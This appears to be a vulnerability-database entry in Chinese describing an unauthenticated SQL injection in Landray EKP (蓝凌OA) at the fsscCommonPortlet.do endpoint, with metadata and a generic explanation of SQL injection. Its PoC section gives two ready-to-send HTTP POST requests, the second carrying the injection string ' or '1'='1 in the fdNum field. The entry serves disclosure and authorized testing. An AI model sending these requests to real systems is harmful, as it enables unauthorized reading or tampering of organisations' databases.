---
title: 蓝凌OA fsscCommonPortlet 未授权SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: landray
product: 蓝凌EKP
published: '2024-11-07'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/e4b18f7c-0e7e-4077-bfc5-3fa3b9e6ba6f
biupoc_url: https://poc.biu.life/ti/UARcENAfz3x_pyXrR_vAPv1uVkSYmdlH-Zw-V6nTxi5jmRFkmTHx_gBEyyJRQSCoXhEGKwnLzD4VTGw8LEmEdlwU3NOA-KWLSTr0HuES
references: []
---

# 蓝凌OA fsscCommonPortlet 未授权SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UARcENAfz3x_pyXrR_vAPv1uVkSYmdlH-Zw-V6nTxi5jmRFkmTHx_gBEyyJRQSCoXhEGKwnLzD4VTGw8LEmEdlwU3NOA-KWLSTr0HuES) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EKP
- **收录日期**：2024-11-07
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
https://xz.aliyun.com/t/16103

POST /ekp/fssc/common/fssc_common_portlet/fsscCommonPortlet.do HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

method=saveICare&fdId=&fdNum=1&docSubject=1&fdName=1&createTime=1&fdStatus=1

POST /ekp/fssc/common/fssc_common_portlet/fsscCommonPortlet.do HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

method=getICareByFdId&fdNum=asdasd'+or+'1'='1&ordertype=down
```

独立文件：[`pocs/2024/2024_蓝凌oa-fssccommonportlet-未授权sql注入漏洞.http`](../../pocs/2024/2024_蓝凌oa-fssccommonportlet-未授权sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/e4b18f7c-0e7e-4077-bfc5-3fa3b9e6ba6f
- 无
